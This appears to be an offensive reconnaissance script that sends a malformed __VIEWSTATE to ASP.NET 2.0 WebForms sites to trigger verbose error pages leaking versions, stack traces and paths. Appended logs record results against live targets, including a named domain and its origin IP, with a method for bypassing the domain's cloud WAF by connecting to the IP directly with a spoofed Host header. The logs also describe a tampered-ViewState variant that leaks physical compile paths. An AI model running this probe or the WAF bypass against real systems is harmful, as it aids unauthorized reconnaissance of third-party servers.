#!/usr/bin/env bash
# ASP.NET 2.0 WebForms + customErrors=Off 探测：畸形 __VIEWSTATE -> 500 完整 YSOD
# 只读 GET + 单发 POST，无需 Cookie/凭据。
# 用法: bash aspnet2_viewstate_ysod.sh http://<HOST> [/default.aspx]
set -u
T="${1:?usage: $0 http://<HOST> [/default.aspx]}"
P="${2:-/default.aspx}"
T="${T%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="./vs2_$$"; mkdir -p "$OUT"

echo '== 0) 指纹 =='
curl -sS -m 20 -o "$OUT/page.html" -D "$OUT/page.hdr" -A "$UA" "$T$P"
grep -iE '^(HTTP/|server:|x-aspnet|x-powered-by)' "$OUT/page.hdr" || true
echo "page size: $(wc -c < "$OUT/page.html")B"

echo
echo '== 1) 是否存在 __VIEWSTATE（WebForms 判据） =='
VS=$(grep -o '__VIEWSTATE[^>]*value="[^"]*"' "$OUT/page.html" | head -1 | sed 's/.*value="//;s/"$//')
if [ -z "${VS:-}" ]; then
  echo '[!] 无 __VIEWSTATE：不是 WebForms，改用 ASP.NET MVC 异常触发（kb id=530）或 IIS detailed 404（kb id=662）'
  exit 1
fi
echo "VIEWSTATE len=${#VS}"

echo
echo '== 2) 单发畸形 __VIEWSTATE =='
code=$(curl -sS -m 25 -o "$OUT/resp.html" -w '%{http_code}' -D "$OUT/resp.hdr" \
  -A "$UA" -X POST "$T$P" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '__VIEWSTATE=AAAA&__EVENTVALIDATION=BBBB')
echo "HTTP $code  size $(wc -c < "$OUT/resp.html")B"
grep -iE '^(server:|x-aspnet|x-powered-by|content-type)' "$OUT/resp.hdr" || true

echo
echo '== 3) 关键回显 =='
grep -aoE '验证视图状态 MAC 失败|Validation of viewstate MAC failed|Client IP: [0-9.]+|User-Agent: [^<]{0,40}|Path: [^ <]+|System\.Web\.UI\.ViewStateException\.ThrowMacValidationError[^<]*|ObjectStateFormatter\.Deserialize[^<]*|HiddenFieldPageStatePersister\.Load[^<]*|Page\.LoadPageStateFromPersistenceMedium[^<]*|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+' \
  "$OUT/resp.html" | sort -u | head -n 40

echo
echo '判据: HTTP 500 + ViewStateException.ThrowMacValidationError + System.Web.UI 调用栈'
echo '      + 「Microsoft .NET Framework 版本:」/「ASP.NET 版本:」+ Client IP/Path 回显 => info-expose 成立'
echo '注意: MAC 校验生效 => 只是信息泄露，不等于 ViewState 反序列化 command execution validation。'
echo "原始响应: $OUT/resp.html"

# ===========================================================================
# 本条实测基线（原始响应 8103B，2026-11-11 18:58 UTC）：
#   GET  /default.aspx            -> 200 / 485B
#        <input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE"
#               value="/wEPDwULLTE2MTY2ODcyMjlkZDVc9xP0OO3Xui4TwuxH8UQIUKZg" />
#   POST /default.aspx  __VIEWSTATE=AAAA&__EVENTVALIDATION=BBBB
#        -> 500 / 8103B / Server: Microsoft-IIS/7.5
#           X-AspNet-Version: 2.0.50727 / X-Powered-By: ASP.NET
#        正文：
#          title: 验证视图状态 MAC 失败。如果此应用程序由网络场或群集承载，
#                 请确保 <machineKey> 配置指定了相同的 validationKey 和验证算法。
#                 不能在群集中使用 AutoGenerate。
#          异常详细信息: System.Web.HttpException: 验证视图状态 MAC 失败 …
#          堆栈: System.Web.UI.ViewStateException.ThrowMacValidationError(Exception inner,
#                  String persistedState) +14
#                System.Web.UI.ViewStateException.ThrowError(…)
#                System.Web.UI.ObjectStateFormatter.Deserialize(String inputString)
#                System.Web.UI.HiddenFieldPageStatePersister.Load()
#                System.Web.UI.Page.LoadPageStateFromPersistenceMedium()
#                System.Web.UI.Page.LoadAllState()
#                System.Web.UI.Page.ProcessRequestMain(…)
#                ASP.default_aspx.ProcessRequest(HttpContext context)
#          版本信息: Microsoft .NET Framework 版本:2.0.50727.8806;
#                    ASP.NET 版本:2.0.50727.8762
#          Client IP: x.x.x.x（抓包机出口 IP，即服务端所见地址）
#          User-Agent / Path: /default.aspx / 所提交 ViewState 原文均回显
#   对照：同站 /Upload.aspx 异常被页面 catch -> 500 / 16B「An error occured」，
#        说明 verbose 页面只在“未捕获异常”时出现 —— 单页失败时换页再试。
#   本变体（debug=false）未取得：物理路径、真实 validationKey/decryptionKey。
# ===========================================================================

# ===========================================================================
# 变体B（2026-11-11 20:20 UTC，task#13 / finding#612）：同 IP 另一 app，
# debug=true 时额外泄露**物理编译绝对路径**（变体A/finding#606 未取得的）
#   目标: gm.99.com 真实源站 121.207.254.151:80（公网域名前置云 WAF，
#         直连 IP + 手工 -H 'Host: gm.99.com' 可绕开 WAF 拿源站回显）
#   入口: /MyQuestion/LostAccount/QuestionAddByMobile.aspx?pc=110&qt=3&
#         groupType=100&QuestionID=0&KeyCode=0&ActionType=1B13E876...6855B62E
#   手法: 首次 GET 下发 8012 字符带 MAC 的 __VIEWSTATE（.NET 2.0 格式）；
#         取原值把中段 1 个字符改成 A 再 POST 回去
#         （纯 "AAAA" 在部分页面只回“无效的视图状态”，改原值才展开完整异常）
#   回显: HTTP/1.1 500 / Content-Length: 9267
#         <title>验证视图状态 MAC 失败…</title>
#         异常详细信息: System.Web.HttpException: 验证视图状态 MAC 失败
#         源文件: c:\Windows\Microsoft.NET\Framework\v2.0.50727\
#                 Temporary ASP.NET Files\root\5e5b1a64\35710ddd\App_Web_lqek9wr6.12.cs
#         版本信息: Microsoft .NET Framework 版本:2.0.50727.8806;
#                   ASP.NET 版本:2.0.50727.8762
#         Client IP / User-Agent / 所提交 ViewState 原文回显
#   判据差异: 出现「源文件: c:\...\Temporary ASP.NET Files\...」= 该 app 的
#             <compilation debug="true">，可据此定位部署目录结构与预编译程序集名；
#             这比单有 customErrors=Off 更进一步（物理路径级泄露），但仍属 low。
#   对照: 不带 __VIEWSTATE 的正常 GET 恒 200/155390B，证明 500 由畸形
#         ViewState 触发而非 WAF。
#   MAC 仍强制有效 -> 不可篡改；仅信息泄露，未取得凭据或文件读写。
# ===========================================================================
